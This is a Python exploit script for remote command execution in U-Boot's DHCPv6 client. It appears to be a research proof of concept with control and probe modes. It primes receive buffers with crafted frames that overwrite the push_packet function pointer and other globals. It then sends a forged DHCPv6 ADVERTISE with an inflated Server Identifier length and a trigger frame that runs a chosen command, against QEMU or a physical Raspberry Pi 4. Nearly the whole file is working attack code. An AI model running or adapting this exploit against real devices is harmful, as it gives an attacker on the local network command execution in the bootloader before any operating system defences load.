#!/usr/bin/env python3
import argparse, os, re, select, shutil, socket, struct, subprocess, sys, threading, time

ETH_P_ALL = 0x0003
ETH_P_IPV6 = 0x86DD
IPPROTO_UDP = 17
PORT_DHCP6_SERVER = 547
PORT_DHCP6_CLIENT = 546
DHCP6_SOLICIT, DHCP6_ADVERTISE, DHCP6_REQUEST = 1, 2, 3
OPT_CLIENTID, OPT_SERVERID, OPT_PREFERENCE, OPT_BOOTFILE_URL = 1, 2, 7, 59

FORGED_SERVERID_LEN = 10000
PKTALIGN = 64
DST_OFF = 110
MARKER = "PWNPROOF_a1b2c3"
SERVER_MAC = bytes.fromhex("525400123499")
SERVER_LL = bytes.fromhex("fe80" + "00" * 13 + "63")

QEMU_CLIENT_MAC = "52:54:00:12:34:56"
QEMU_NUM_RX_BUFS = 32
QEMU_RX_BUF_SIZE = 1526
QEMU_TEXT_BASE = 0
QEMU_LINK = {
    "run_command":        0x03AD88,
    "net_pkt_buf":        0x150F08,
    "push_packet":        0x152D58,
    "net_ethaddr":        0x152D7A,
    "use_ip6":            0x152D94,
    "net_state":          0x153514,
}

PI4_NUM_RX_BUFS = 256
PI4_RX_BUF_SIZE = 2048
PI4_RX_HDR = 2
PI4_TEXT_BASE = 0x80000
PI4_LINK = {
    "run_command": 0x0A88A8,
    "net_pkt_buf": 0x12C168,
    "push_packet": 0x12DFB8,
    "net_ethaddr": 0x12DFDA,
    "use_ip6":     0x12DFF4,
    "net_state":   0x12E63C,
}


class Fatal(Exception):
    pass


def colour(text, code):
    if code and sys.stdout.isatty() and "NO_COLOR" not in os.environ and os.environ.get("TERM") != "dumb":
        return f"\x1b[{code}m{text}\x1b[0m"
    return text


def net_tx_packet(link):
    return (link["net_pkt_buf"] + PKTALIGN - 1) & ~(PKTALIGN - 1)


def link_from_elf(elf, names):
    if shutil.which("aarch64-linux-gnu-nm") is None:
        raise Fatal("missing program: aarch64-linux-gnu-nm")
    if not os.path.isfile(elf):
        raise Fatal(f"no such ELF: {elf}")
    out = subprocess.run(["aarch64-linux-gnu-nm", elf], capture_output=True, text=True, check=True).stdout
    found = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) == 3 and parts[2] in names:
            found[parts[2]] = int(parts[0], 16)
    missing = set(names) - set(found)
    if missing:
        raise Fatal(f"nm on {elf} did not yield {sorted(missing)}")
    return found


def csum16(data):
    if len(data) & 1:
        data += b"\x00"
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) | data[i + 1]
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return s


def udp6_checksum(src, dst, udp_len_truthful, udp):
    pseudo = src + dst + struct.pack("!I", udp_len_truthful) + b"\x00\x00\x00" + bytes([IPPROTO_UDP])
    s = csum16(pseudo) + csum16(udp)
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    c = (~s) & 0xFFFF
    return c if c else 0xFFFF


def parse_dhcp6(frame):
    if len(frame) < 14 + 40 + 8 + 4:
        return None
    if struct.unpack("!H", frame[12:14])[0] != ETH_P_IPV6:
        return None
    ip6 = frame[14:54]
    if ip6[0] >> 4 != 6 or ip6[6] != IPPROTO_UDP:
        return None
    if struct.unpack("!H", frame[56:58])[0] != PORT_DHCP6_SERVER:
        return None
    body = frame[62:]
    return body[0], body, frame[6:12], ip6[8:24]


def find_option(body, want):
    off = 4
    while off + 4 <= len(body):
        oid, olen = struct.unpack("!HH", body[off:off + 4])
        if off + 4 + olen > len(body):
            return None
        if oid == want:
            return body[off:off + 4 + olen]
        off += 4 + olen
    return None


def bss_to_frame(bss_off, serverid_off, hdr_len, rx_buf_size):
    src = (bss_off - DST_OFF) + hdr_len + 62 + serverid_off
    k, off = divmod(src, rx_buf_size)
    return k, off - hdr_len


def build_priming_frame(link, patches, serverid_off, hdr_len, rx_buf_size, num_rx_bufs, frame_len, dst_mac):
    frame = bytearray(frame_len)
    frame[0:6] = dst_mac
    frame[6:12] = SERVER_MAC
    placed = {}
    for name, value in patches.items():
        bss = link[name] - net_tx_packet(link)
        k, foff = bss_to_frame(bss, serverid_off, hdr_len, rx_buf_size)
        if not (0 <= foff and foff + len(value) <= frame_len):
            raise Fatal(f"{name}: frame offset {foff} outside 0..{frame_len}")
        if k >= num_rx_bufs:
            raise Fatal(f"{name}: needs receive buffer s+{k}, past the {num_rx_bufs} available")
        frame[foff:foff + len(value)] = value
        placed[name] = (k, foff, bss)
    return bytes(frame), placed


def build_advertise(sol_body, client_mac, client_ip6, pad_to_serverid=0):
    clientid = find_option(sol_body, OPT_CLIENTID)
    if clientid is None:
        raise Fatal("SOLICIT carried no CLIENTID")
    dh6 = bytearray()
    dh6.append(DHCP6_ADVERTISE)
    dh6 += sol_body[1:4]
    dh6 += clientid
    dh6 += struct.pack("!HH", OPT_PREFERENCE, 1) + b"\xff"
    fixed = len(dh6)
    if pad_to_serverid > fixed:
        padlen = pad_to_serverid - fixed - 4
        if padlen < 0:
            raise Fatal(f"Server Identifier offset {pad_to_serverid} too small (min {fixed + 4})")
        dh6 += struct.pack("!HH", OPT_BOOTFILE_URL, padlen) + (b"A" * padlen)
    serverid_off = len(dh6)
    dh6 += struct.pack("!HH", OPT_SERVERID, FORGED_SERVERID_LEN) + b"\x00" * 8
    truthful = 8 + len(dh6)
    forged_udp_len = serverid_off + 4 + FORGED_SERVERID_LEN + 8
    if forged_udp_len > 0xFFFF:
        raise Fatal("forged UDP length does not fit 16 bits")
    udp = bytearray(struct.pack("!HHHH", PORT_DHCP6_SERVER, PORT_DHCP6_CLIENT, forged_udp_len, 0))
    udp += dh6
    ck = udp6_checksum(SERVER_LL, client_ip6, truthful, bytes(udp[:6]) + b"\x00\x00" + bytes(dh6))
    udp[6:8] = struct.pack("!H", ck)
    ip6 = bytearray(40)
    ip6[0] = 0x60
    ip6[4:6] = struct.pack("!H", truthful)
    ip6[6] = IPPROTO_UDP
    ip6[7] = 64
    ip6[8:24] = SERVER_LL
    ip6[24:40] = client_ip6
    frame = client_mac + SERVER_MAC + struct.pack("!H", ETH_P_IPV6) + bytes(ip6) + bytes(udp)
    return frame, serverid_off, truthful, forged_udp_len


def command_line(extra):
    return f"echo {MARKER}; {extra}" if extra else f"echo {MARKER}"


def build_trigger(extra):
    trig = bytearray(b"echo  " + b" " * 6 + b"; ")
    trig += command_line(extra).encode()
    trig += b"\x00" * max(0, 60 - len(trig))
    return bytes(trig)


class Netdev:
    def __init__(self, conn):
        self.conn = conn
        self.buf = b""

    def recv_frame(self, timeout=None):
        while True:
            if len(self.buf) >= 4:
                (n,) = struct.unpack("!I", self.buf[:4])
                if n > 65536:
                    raise Fatal(f"implausible frame length {n} from QEMU")
                if len(self.buf) >= 4 + n:
                    frame = self.buf[4:4 + n]
                    self.buf = self.buf[4 + n:]
                    return frame
            r, _, _ = select.select([self.conn], [], [], timeout)
            if not r:
                return None
            chunk = self.conn.recv(65536)
            if not chunk:
                return None
            self.buf += chunk

    def send_frame(self, frame):
        self.conn.sendall(struct.pack("!I", len(frame)) + frame)


class Console:
    def __init__(self, proc):
        self.proc = proc
        self.data = bytearray()
        self.pending = bytearray()
        self.lock = threading.Lock()
        threading.Thread(target=self.reader, daemon=True).start()

    def reader(self):
        while True:
            b = self.proc.stdout.read(1)
            if not b:
                break
            with self.lock:
                self.data += b
                self.pending += b
                if b == b"\n":
                    self.flush_locked()

    def flush_locked(self):
        if self.pending:
            sys.stdout.buffer.write(bytes(self.pending))
            sys.stdout.buffer.flush()
            self.pending.clear()

    def say(self, text, code="36"):
        with self.lock:
            sys.stdout.buffer.write((colour(text, code) + "\n").encode())
            sys.stdout.buffer.flush()

    def finish(self):
        with self.lock:
            if self.pending:
                self.flush_locked()
                sys.stdout.buffer.write(b"\n")
                sys.stdout.buffer.flush()

    def mark(self):
        with self.lock:
            return len(self.data)

    def text(self, start=0):
        with self.lock:
            return bytes(self.data[start:]).decode("utf-8", "replace")

    def wait_for(self, needle, secs, start=0):
        end = time.time() + secs
        while time.time() < end:
            with self.lock:
                if needle in self.data[start:]:
                    return True
            time.sleep(0.05)
        return False

    def type(self, data):
        try:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()
        except (BrokenPipeError, OSError):
            pass


def run_qemu(args):
    if shutil.which("qemu-system-aarch64") is None:
        raise Fatal("missing program: qemu-system-aarch64")
    if not os.path.isfile(args.uboot):
        raise Fatal(f"no such U-Boot image: {args.uboot}")
    link = dict(QEMU_LINK)
    if args.from_elf:
        link.update(link_from_elf(args.from_elf, QEMU_LINK))

    lsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    lsock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    lsock.bind(("127.0.0.1", args.port))
    port = lsock.getsockname()[1]
    lsock.listen(1)
    lsock.settimeout(20)

    qemu = [
        "qemu-system-aarch64",
        "-M", "virt", "-cpu", "cortex-a57", "-m", "1G",
        "-nographic", "-no-reboot",
        "-bios", args.uboot,
        "-netdev", f"socket,id=n0,connect=127.0.0.1:{port}",
        "-device", f"virtio-net-device,netdev=n0,mac={QEMU_CLIENT_MAC}",
        "-device", "virtio-rng-device",
    ]
    proc = subprocess.Popen(qemu, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, bufsize=0)
    console = Console(proc)
    try:
        frames, primed, advertised, triggered, executed = qemu_session(args, link, lsock, console)
    finally:
        proc.kill()
        proc.wait()
        console.finish()
    if args.arm == "exploit":
        ok = executed
    elif args.arm == "probe":
        ok = frames > 0
    else:
        ok = triggered and not executed
    print("=" * 62)
    print(colour(f"RESULT arm={args.arm} frames_seen={frames} primed={primed} advertised={advertised} "
                 f"reached={triggered} executed={executed}", "32" if ok else "31"), flush=True)
    return 0 if ok else 1


def qemu_session(args, link, lsock, console):
    try:
        conn, _ = lsock.accept()
    except socket.timeout:
        raise Fatal("QEMU did not connect to the network socket")
    nd = Netdev(conn)

    if not console.wait_for(b"Hit any key to stop autoboot", 25):
        raise Fatal("U-Boot never showed its autoboot prompt")
    console.type(b"\x03\n")
    if not console.wait_for(b"=>", 15):
        raise Fatal("U-Boot never reached its prompt")

    start = console.mark()
    console.type(b"setenv autoload no\nbdinfo\n")
    settled = time.time() + 10
    while time.time() < settled:
        seen = console.text(start)
        if "relocaddr" in seen and seen.rstrip(" ").endswith("=>"):
            break
        time.sleep(0.05)
    found = re.search(r"relocaddr\s*=\s*0x([0-9a-fA-F]+)", console.text(start))
    target_reloc = int(found.group(1), 16) if found else None
    if args.relocaddr is not None:
        reloc = int(args.relocaddr, 0)
        if target_reloc is not None and target_reloc != reloc:
            raise Fatal(f"--relocaddr is {reloc:#x} but U-Boot reports {target_reloc:#x}")
    elif target_reloc is not None:
        reloc = target_reloc
    else:
        raise Fatal("bdinfo printed no relocaddr; pass --relocaddr")

    pc = link["run_command"] - QEMU_TEXT_BASE + reloc
    if args.arm == "offbyn":
        pc += args.offby
    console.say(f"[*] arm={args.arm} relocaddr={reloc:#x} run_command={link['run_command'] - QEMU_TEXT_BASE + reloc:#x} "
                f"chosen_pc={pc:#x}")

    serverid_off = 4 + 14 + 5
    ptr = b"\x00" * 8 if args.arm == "nopointer" else struct.pack("<Q", pc)
    patches = {
        "push_packet": ptr,
        "net_state": b"\x00\x00\x00\x00",
        "use_ip6": b"\x01",
        "net_ethaddr": bytes.fromhex(QEMU_CLIENT_MAC.replace(":", "")),
    }

    console.type(b"dhcp6\n")
    primed = advertised = triggered = False
    frames = 0
    trigger_mark = None
    deadline = time.time() + args.timeout
    while time.time() < deadline:
        frame = nd.recv_frame(timeout=2.0)
        if frame is None:
            if console.proc.poll() is not None:
                break
            continue
        frames += 1
        if args.arm == "probe":
            console.say(f"[probe] frame {frames} len={len(frame)} {frame[:32].hex()}")
            d = parse_dhcp6(frame)
            if d:
                console.say(f"[probe] DHCPv6 msg_type={d[0]}")
            if frames >= 4:
                break
            continue

        d = parse_dhcp6(frame)
        if not d:
            continue
        msg_type, body, cmac, cip6 = d

        if msg_type == DHCP6_SOLICIT and not primed:
            prime, placed = build_priming_frame(link, patches, serverid_off, args.hdr_len, QEMU_RX_BUF_SIZE,
                                                QEMU_NUM_RX_BUFS, 1514, b"\xff" * 6)
            for name, (k, foff, bss) in sorted(placed.items(), key=lambda kv: kv[1][2]):
                console.say(f"[*] {name:14s} bss+{bss:<5d} <- rx_buff[s+{k}] frame offset {foff}")
            console.say(f"[*] priming {QEMU_NUM_RX_BUFS} receive buffers with a {len(prime)}-byte frame")
            for _ in range(QEMU_NUM_RX_BUFS):
                nd.send_frame(prime)
            primed = True
            time.sleep(1.5)
            continue

        if msg_type == DHCP6_SOLICIT and primed and not advertised:
            adv, soff, truthful, ulen = build_advertise(body, cmac, cip6)
            if soff != serverid_off:
                raise Fatal(f"Server Identifier landed at {soff}, expected {serverid_off}")
            if len(adv) > 1522:
                raise Fatal(f"ADVERTISE is {len(adv)} bytes, over the 1522-byte packet size")
            console.say(f"[*] ADVERTISE frame_len={len(adv)} serverid_off={soff} payload_len={truthful} "
                        f"forged_udp_len={ulen} (declares {FORGED_SERVERID_LEN}, carries 8)")
            nd.send_frame(adv)
            advertised = True
            continue

        if msg_type == DHCP6_REQUEST and advertised and not triggered:
            trig = build_trigger(args.command)
            console.say(f"[*] REQUEST seen, sending the trigger frame ({len(trig)} bytes)")
            trigger_mark = console.mark()
            nd.send_frame(trig)
            triggered = True
            time.sleep(3.0)
            break

    time.sleep(1.0)
    executed = triggered and MARKER in console.text(trigger_mark)
    return frames, primed, advertised, triggered, executed


class Serial:
    def __init__(self, tty, logfile):
        self.fd = os.open(tty, os.O_WRONLY | os.O_NOCTTY)
        self.log = open(logfile, "rb")
        self.log.seek(0, os.SEEK_END)

    def send(self, s):
        os.write(self.fd, s.encode() if isinstance(s, str) else s)

    def read_new(self):
        return self.log.read()

    def wait_for(self, needle, secs, sink=None):
        end = time.time() + secs
        buf = b""
        needle = needle.encode() if isinstance(needle, str) else needle
        while time.time() < end:
            chunk = self.log.read()
            if chunk:
                buf += chunk
                if sink is not None:
                    sink.append(chunk)
                if needle in buf:
                    return buf
            else:
                time.sleep(0.05)
        return None


def run_pi4(args):
    link = dict(PI4_LINK)
    serverid_off = args.serverid_off
    print(f"[*] net_tx_packet(link)={net_tx_packet(link):#x} push_packet@bss+{link['push_packet'] - net_tx_packet(link)}")
    for name in ("push_packet", "net_ethaddr", "use_ip6", "net_state"):
        bss = link[name] - net_tx_packet(link)
        k, foff = bss_to_frame(bss, serverid_off, PI4_RX_HDR, PI4_RX_BUF_SIZE)
        live = "LIVE" if 0 <= foff < args.frame_len - 8 else "DEAD/oob"
        print(f"    {name:12s} bss+{bss:<6d} <- slot s+{k:<3d} frame_off {foff:<6d} [{live}]")
    if args.geom_only:
        return 0

    if not os.path.exists(args.serial):
        raise Fatal(f"no such serial device: {args.serial}")
    if not os.path.isfile(args.logfile):
        raise Fatal(f"no such console log: {args.logfile}")
    sr = Serial(args.serial, args.logfile)

    reloc = int(args.relocaddr, 16) if args.relocaddr else None
    if reloc is None:
        sr.send("\r\n")
        sr.wait_for("=>", 5)
        sr.send("bdinfo\r\n")
        blob = sr.wait_for("relocaddr", 6)
        if not blob:
            raise Fatal("bdinfo printed no relocaddr; is the prompt up? pass --relocaddr")
        for line in blob.decode("latin1").splitlines():
            if "relocaddr" in line:
                reloc = int(line.split("=")[1].strip(), 16)
                break
    pc = link["run_command"] - PI4_TEXT_BASE + reloc
    if args.arm == "offbyn":
        pc += args.offby
    print(f"[*] relocaddr={reloc:#x} run_command={link['run_command'] - PI4_TEXT_BASE + reloc:#x} "
          f"chosen_pc={pc:#x} arm={args.arm}")

    if args.arm == "validate":
        sr.send("dm tree\r\n")
        blob = sr.wait_for("=>", 4) or b""
        print("[*] dm tree captured", len(blob), "bytes")
        return 0

    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
    s.bind((args.iface, 0))
    s.setblocking(False)

    ptr = b"\x00" * 8 if args.arm == "nopointer" else struct.pack("<Q", pc)
    patches = {
        "push_packet": ptr,
        "net_state": b"\x00\x00\x00\x00",
        "use_ip6": b"\x01",
    }

    sr.send("setenv autoload no\r\ndhcp6\r\n")

    primed = advertised = triggered = False
    frames = 0
    client_mac = None
    deadline = time.time() + args.timeout
    while time.time() < deadline:
        r, _, _ = select.select([s], [], [], 1.0)
        if not r:
            continue
        frame = s.recv(65535)
        d = parse_dhcp6(frame)
        if not d:
            continue
        msg_type, body, cmac, cip6 = d
        frames += 1
        if msg_type == DHCP6_SOLICIT and not primed:
            client_mac = cmac
            patches["net_ethaddr"] = cmac
            prime, placed = build_priming_frame(link, patches, serverid_off, PI4_RX_HDR, PI4_RX_BUF_SIZE,
                                                PI4_NUM_RX_BUFS, args.frame_len, client_mac)
            for name, (k, foff, bss) in sorted(placed.items(), key=lambda kv: kv[1][2]):
                print(f"[*] {name:12s} bss+{bss:<6d} <- slot s+{k} frame_off {foff}")
            print(f"[*] priming {args.num_prime} frames of {len(prime)} B to the Pi")
            for _ in range(args.num_prime):
                s.send(prime)
            primed = True
            time.sleep(0.5)
            continue
        if msg_type == DHCP6_SOLICIT and primed and not advertised:
            adv, soff, truthful, ulen = build_advertise(body, client_mac, cip6, serverid_off)
            if soff != serverid_off:
                print(f"[!] serverid_off {soff} != {serverid_off}")
            print(f"[*] ADVERTISE {len(adv)} B serverid_off={soff} forged_udp_len={ulen}")
            s.send(adv)
            advertised = True
            continue
        if msg_type == DHCP6_REQUEST and advertised and not triggered:
            trig = build_trigger(args.command)
            print(f"[*] REQUEST seen -> trigger frame {len(trig)} B")
            s.send(trig)
            triggered = True
            time.sleep(2.0)
            break

    time.sleep(1.5)
    tail = sr.read_new().decode("latin1")
    executed = MARKER in tail
    print("=" * 60)
    print(f"RESULT arm={args.arm} frames_seen={frames} primed={primed} advertised={advertised} "
          f"reached={triggered} executed={executed}")
    return 0 if triggered else 2


def cli():
    ap = argparse.ArgumentParser(description="Command execution in U-Boot's DHCPv6 client through a forged ADVERTISE")
    sp = ap.add_subparsers(dest="target", required=True)

    q = sp.add_parser("qemu", help="run against U-Boot in QEMU's ARM64 virt machine")
    q.add_argument("--uboot", default="u-boot.bin", help="U-Boot image to boot")
    q.add_argument("--from-elf", default=None, help="read link addresses from this u-boot ELF with nm")
    q.add_argument("--arm", choices=["exploit", "offbyn", "nopointer", "probe"], default="probe")
    q.add_argument("--command", default=None, help="U-Boot command to run after the marker")
    q.add_argument("--relocaddr", default=None, help="expected relocaddr; read from bdinfo when omitted")
    q.add_argument("--offby", type=lambda s: int(s, 0), default=0x40)
    q.add_argument("--hdr-len", type=int, default=12, help="virtio-net header length: 12 modern, 10 legacy")
    q.add_argument("--port", type=int, default=0)
    q.add_argument("--timeout", type=int, default=60)

    p = sp.add_parser("pi4", help="run against a physical Raspberry Pi 4")
    p.add_argument("--iface", default="eth0")
    p.add_argument("--serial", default="/dev/ttyUSB0")
    p.add_argument("--logfile", default="pi-console.log")
    p.add_argument("--arm", choices=["exploit", "offbyn", "nopointer", "validate"], default="validate")
    p.add_argument("--command", default=None, help="U-Boot command to run after the marker")
    p.add_argument("--relocaddr", default=None, help="hex; read from bdinfo when omitted")
    p.add_argument("--offby", type=lambda s: int(s, 0), default=0x100000)
    p.add_argument("--serverid-off", type=int, default=1000)
    p.add_argument("--num-prime", type=int, default=260)
    p.add_argument("--frame-len", type=int, default=1024)
    p.add_argument("--timeout", type=int, default=40)
    p.add_argument("--geom-only", action="store_true", help="print where each value lands and exit")

    args = ap.parse_args()
    try:
        return run_qemu(args) if args.target == "qemu" else run_pi4(args)
    except Fatal as error:
        print(colour(f"error: {error}", "31"), file=sys.stderr)
        return 2
    except KeyboardInterrupt:
        return 130


if __name__ == "__main__":
    sys.exit(cli())
